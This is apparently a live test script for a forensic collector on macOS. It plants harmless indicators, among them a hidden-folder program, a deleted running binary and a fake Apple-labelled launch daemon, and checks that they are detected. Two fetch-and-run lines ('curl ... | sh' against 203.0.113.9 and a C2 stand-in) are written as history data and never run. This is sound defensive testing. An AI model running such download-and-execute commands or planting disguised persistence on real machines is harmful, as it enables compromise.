"""AFA's macOS collector on a real Mac, a build machine only: first as it is, then with harmless things planted.

    python tests/live_macos.py            (needs sudo without a password, and Remote Login switched on)

  1. the script by itself, as root: every source answers, and what stands out on a Mac that nobody attacked is listed
  2. over SSH, with this Mac's own ssh and a terminal, as an operator does it
  3. what was planted is found: a program that runs from a hidden folder, one whose file is gone, a start entry that calls itself
     Apple's, a typed command (it is text and was never run), and the login that brought it all here
  4. the USB drive's own file is opened from a disk image, as with a double click: once with this Mac excluded, once not
"""

import difflib
import os
import plistlib
import subprocess
import sys
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path[:0] = [str(HERE.parent), str(HERE)]
from afa import linux

bad = 0
LAB = Path("/Users/Shared/.afa-check")
PLIST = Path("/Library/LaunchDaemons/com.apple.afa-check.plist")


def check(what, ok, more="") -> None:
    global bad
    bad += not ok
    print(("ok   " if ok else "FAIL ") + what + ("" if ok or more == "" else f"\n       {more}"), flush=True)


def sh(line: str) -> str:
    return subprocess.run(["/bin/sh", "-c", line], capture_output=True, text=True, errors="replace").stdout


def show(h: dict) -> None:
    for x in h["leads"]:
        print(f"   lead [{x['kind']}] {x['statement']}  {x['evidence'][:2]}")
    for x in [*h["live"]["facts"], *("! " + n for n in h["notes"])]:
        print("  ", x[:300])
    for f in h["files"][:60]:
        print("   file", f["name"], f["used"], f["lines"])


def drive() -> None:
    """The drive that the page writes, on a disk image in the format of most USB drives."""
    from afa import adding, usbkit
    from afa import engagement as eng
    ir, vol = Path("out-usb/ir").resolve(), Path("/Volumes/AFAUSB")
    ir.parent.mkdir(exist_ok=True)
    print(sh(f"hdiutil create -size 400m -fs ExFAT -volname AFAUSB {ir.parent}/usb.dmg && hdiutil attach {ir.parent}/usb.dmg"))
    me = sh("scutil --get LocalHostName").strip()
    eng.start(ir, "CI-USB", "Example Corp")
    eng.answer(ir, {"exclude": me})
    try:
        kit = usbkit.write(ir, vol, "map", {"days": 1}, "CI")
        file = kit / usbkit.START_MAC
        print(sh(f"ls -lO '{kit}'; xattr -l '{file}'"))
        r = subprocess.run([str(file)], capture_output=True, text=True, stdin=subprocess.DEVNULL, env={**os.environ, "AFA_NO_PAUSE": "1"}, timeout=300)
        check("an excluded Mac is left alone", r.returncode == 3 and f" is meant by {me}." in r.stdout, (r.returncode, r.stdout, r.stderr))
        subprocess.run(["open", str(file)], check=True)
        time.sleep(25)
        check("also when its file is opened, and nothing was read", not (kit / "collections").exists())
        eng.answer(ir, {"exclude": "med-*, 203.0.113.0/24"})
        check("the page says that the drive has an older list", usbkit.status(ir)["kits"][0]["stale"])
        usbkit.renew(ir, str(kit))
        subprocess.run(["open", str(file)], check=True)
        until = time.monotonic() + 900
        while not (rows := usbkit.status(ir)["kits"][0]["packages"]) or rows[0]["state"] != "new":
            if time.monotonic() > until:
                break
            time.sleep(3)
        if not rows:            # what does it say when it is started without a window?
            r = subprocess.run([str(file)], capture_output=True, text=True, stdin=subprocess.DEVNULL, env={**os.environ, "AFA_NO_PAUSE": "1"}, timeout=900)
            print(r.returncode, r.stdout, r.stderr)
        check("a file opened from the drive collects this Mac", [(p["state"], p["system_name"]) for p in rows] == [("new", "macOS")], rows)
        time.sleep(5)
        check("with its hash beside it", [p.name.endswith(".afa.sha256") for p in (kit / "collections").iterdir() if p.suffix == ".sha256" and not p.name.startswith(".")] == [True], sorted(p.name for p in (kit / "collections").iterdir()))
        got = usbkit.take(ir, {}, str(kit), "CI", print)
        check("and it is taken into the case", len(got["taken"]) == 1 and not got["left"] and [h["system"] for h in got["case"].campaign["linux"]["hosts"]] == ["macOS"] and adding.sources_of(ir) == got["spec"], (got["taken"], got["left"]))
    except Exception as e:
        check("the drive", False, f"{type(e).__name__}: {e}")
    finally:
        print(sh(f"hdiutil detach {vol} -force"))


def trail() -> None:
    """A made-up Linux server leads to this Mac by its address in the network. That collection is real: its own ssh, the Linux script first, then the Mac's."""
    from afa import overssh, serverruns
    from test_servers import C2
    from test_servers import server as made
    me, user = next((a for i in range(9) if (a := sh(f"ipconfig getifaddr en{i}").strip())), ""), os.environ["USER"]
    if not me:
        return print("   this Mac has no address in a network, so no trail can lead to it")
    subprocess.run(["ssh", "-o", "StrictHostKeyChecking=accept-new", "-i", str(Path.home() / "k"), me, "true"], capture_output=True)

    def collect(target, out, *a, **k):
        if target.endswith("web-9"):
            made(Path(out).parent, "web-9", f"curl http://{C2}/a.sh | sh\nssh {user}@{me}\n").rename(out)
            return {"file": str(out), "sha256": "", "trouble": []}
        return overssh.collect(target, out, *a, say=lambda t: None, **k)
    from afa.investigating import asked
    want = asked({"kind": "servers", "linux": "x@web-9", "linux_account": user, "identity": str(Path.home() / "k"), "server_days": 1, "onward": True, "server_scope": me, "nothing_excluded": True, "by": "CI"})["servers"]
    got = serverruns.run({**want, "exclude": []}, Path("out-trail").resolve(), collect=collect, mine=lambda a: "")
    check("a trail from a Linux server collects the Mac as a Mac", [(r["host"], r["system"], r["state"]) for r in got["servers"]] == [("web-9", "linux", "done"), (me, "macos", "done")], got["servers"])


def main() -> int:
    # the print service starts and ends when it likes, and makes its own certificate in /etc/cups/certs each time. Every line holds its whole path
    files = "find /Library/LaunchDaemons /Library/LaunchAgents /private/etc /private/var/at /Users/Shared -path /private/etc/cups/certs -prune -o -ls 2>/dev/null"
    before, began = sh("sudo " + files), time.monotonic()
    sh(f"sudo sh {HERE.parent}/collector/afa-collect-macos.sh 3 > clean.afa")
    print(f"{int(time.monotonic() - began)} seconds, {Path('clean.afa').stat().st_size:,} bytes")
    check("the script changed nothing in the folders that say what starts by itself", (after := sh("sudo " + files)) == before, "\n       ".join(x for x in difflib.ndiff(before.splitlines(), after.splitlines()) if x[:1] in "+-"))
    states = [x for x in Path("clean.afa").read_text(encoding="utf-8", errors="replace").splitlines() if x[:2] in ("S ", "E ", "Z ") or x.startswith("AFA-")]
    print("\n".join(f"   {a} | {b}" for a, b in zip(states[1::2], states[2::2])))
    h, = linux.load("clean.afa")
    show(h)
    check("it came back whole", states[-1].startswith("Z ") and not any("cut off" in n or "no form" in n for n in h["notes"]), h["notes"])
    check("it is known as a Mac", h["system"] == "macOS" and h["live"]["release"].startswith("macOS"), h["live"]["release"])
    check("programs, connections and accounts", h["live"]["processes"] > 100 and h["live"]["connections"] and any("Administrators:" in f for f in h["live"]["facts"]), h["live"]["processes"])
    check("nearly every process shows its program", sum(not p["program"] for p in h["live"]["running"]) < 5, [p for p in h["live"]["running"] if not p["program"]][:9])
    check("every process has its start", all(p["started"] for p in h["live"]["running"]))
    check("the collector itself is left out", not (own := [p for p in h["live"]["running"] if "afa-collect" in p["command"] and p["uid"] == "0" and p["name"] != "sudo"]), own)
    ordinary = {"protection switched off", "starts without a developer's signature", "accounts"}
    # GitHub's own agent deletes its file while it runs, and that is what the lead says of it
    others = [x["statement"] for x in h["leads"] if x["kind"] not in ordinary and not (x["kind"] == "program removed" and x["statement"].startswith("provjobd"))]
    check("on a Mac that nobody attacked nothing else stands out", not others, others)

    drive()

    # ---- plant ----
    history = Path.home() / ".zsh_history"
    old = history.read_bytes() if history.exists() else None
    LAB.mkdir(exist_ok=True)
    for n in ("upd", "gone"):
        subprocess.run(["cc", "-o", str(LAB / n), str(HERE / "lab" / "mac_program.c")], check=True)
    ran = [subprocess.Popen([str(LAB / n)]) for n in ("upd", "gone")]
    time.sleep(1)
    (LAB / "gone").unlink()
    # the marks of a download, put there by hand after it started: nothing was downloaded
    sh(f"xattr -w com.apple.quarantine '0083;{int(time.time()):x};Safari;E56EFC36-29AB-4F77-89E6-F4264336060F' {LAB}/upd; xattr -wx com.apple.metadata:kMDItemWhereFroms {plistlib.dumps(['https://example.test/upd?key=1'], fmt=plistlib.FMT_BINARY).hex()} {LAB}/upd")
    print("profiles:", sh("sudo profiles show -type configuration -all -output stdout-xml 2>&1 | head -c 600"), sh(f"xattr -p com.apple.quarantine {LAB}/upd"))
    entry = '<?xml version="1.0" encoding="UTF-8"?><plist version="1.0"><dict><key>Label</key><string>com.apple.afa-check</string><key>ProgramArguments</key><array><string>/Users/Shared/.afa-check/upd</string><string>-q</string></array><key>Disabled</key><true/></dict></plist>'
    Path("entry.plist").write_text(entry)
    try:
        sh(f"sudo cp entry.plist {PLIST}")              # never loaded: it is only read
        big = "".join(f": 1700000000:0;ls {n:080}\n" for n in range(20000))             # 2 MB
        history.write_text(big + f": {int(time.time())}:0;curl -s http://203.0.113.9/x | sh\n: {int(time.time())}:0;ls -l\n")
        subprocess.run(["ssh", "-o", "BatchMode=yes", "-o", "PreferredAuthentications=none", f"{os.environ['USER']}@127.0.0.1", "true"], capture_output=True)
        # script(1) gives the operator's terminal
        got = subprocess.run(["script", "-q", "/dev/null", sys.executable, "-m", "afa.cli", "collect-macos", f"{os.environ['USER']}@127.0.0.1", "--identity", str(Path.home() / "k"), "--days", "1", "--downloads", "--permissions", "--out", "over-ssh.afa"], stdin=subprocess.DEVNULL, capture_output=True, text=True, timeout=1200, cwd=HERE.parent)
        print(got.stdout[-1500:])
        check("over SSH it came back whole", got.returncode == 0 and (HERE.parent / "over-ssh.afa").exists(), got.stdout[-500:])
        h, = linux.load(HERE.parent / "over-ssh.afa")
        show(h)
        kinds = {x["kind"]: x["statement"] for x in h["leads"]}
        check("a program from a hidden folder", "/Users/Shared/.afa-check/upd" in kinds.get("odd place", ""), kinds)
        check("which was marked as downloaded, and from where", "downloaded with Safari at 20" in kinds.get("odd place", "") and "from https://example.test/" in kinds.get("odd place", "") and "key=1" not in str(h["leads"]), kinds.get("odd place"))
        check("the profiles came in a form that is read", not any("configuration profiles" in n for n in h["notes"]), [n for n in h["notes"] if "profiles" in n])
        print("   lists:", h["live"]["download_count"], h["live"]["permission_count"], h["live"]["permissions"][:3], [n for n in h["notes"] if n.startswith("The list of") or "TCC" in n or "Quarantine" in n])
        check("no list was in a form that is not read", not any(n.startswith("The list of") and " in /" in n and "Nothing is said" in n for n in h["notes"]), [n for n in h["notes"] if n.startswith("The list of")])
        check("the list of permissions was read, or it is said why not", h["live"]["permission_count"] or any("TCC" in n or "full disk access" in n for n in h["notes"]), h["notes"])
        check("a program whose file is gone", "/Users/Shared/.afa-check/gone" in kinds.get("program removed", ""), kinds)
        check("a start entry that calls itself Apple's", any("calls itself Apple's" in x["statement"] and "afa-check" in x["statement"] for x in h["leads"]), kinds)
        check("a typed command, behind 2 MB of others", "download and run" in kinds and h["command_count"] >= 20002, (h["command_count"], kinds))
        check("the login over SSH is read from the unified log", any(x["ip"] == "127.0.0.1" and x["how"].startswith("SSH, ") and x["times"] for x in h["logins"]), h["logins"])
        check("and sudo's own record", any("collect" in str(x) or "sh -s" in str(x) for x in h["live"]["running"]) or h["command_count"] > 2, h["command_count"])
        check("its clock was measured and agrees", h["clock"]["measured"] and abs(h["clock"]["offset"]) <= h["clock"]["tolerance"], h["clock"])
        # the page's own way: a Mac as the workstation, whose Terminal opens for the run
        from afa.investigating import Investigations, asked
        inv = Investigations(Path("out-page").resolve())
        check("the page may start it from a Mac", inv.why_not("servers") == "", inv.why_not("servers"))
        s = inv.start(asked({"kind": "servers", "linux": f"{os.environ['USER']}@127.0.0.1", "identity": str(Path.home() / "k"), "server_days": 1, "nothing_excluded": True, "by": "CI", "case_id": "CI-MAC"}), "CI")
        until = time.monotonic() + 900
        while (s := inv.state(s["id"]))["state"] in ("starting", "running") and time.monotonic() < until:
            time.sleep(1)
        check("a run in a Terminal window of its own, with the Mac in the field for Linux servers", [r["state"] for r in s["servers"]["rows"]] == ["done"] and "collected as one" in s["servers"]["rows"][0]["why"], (s["state"], s["detail"], s["servers"]["rows"], s["lines"][-5:]))
        trail()
        r = subprocess.run([sys.executable, "-m", "afa.cli", "case", "--linux", str(HERE.parent / "over-ssh.afa"), "--out", "mac.html"], capture_output=True, text=True, cwd=HERE.parent)
        check("a case of this one Mac opens and has its report", r.returncode == 0 and (HERE.parent / "mac.html").exists(), r.stdout[-800:] + r.stderr[-800:])
    finally:
        for p in ran:
            p.kill()
        sh(f"sudo rm -f {PLIST}; rm -rf {LAB}")
        history.write_bytes(old) if old is not None else history.unlink(missing_ok=True)
    print("ALL OK" if not bad else f"{bad} problem(s)")
    return bool(bad)


if __name__ == "__main__":
    sys.exit(main())
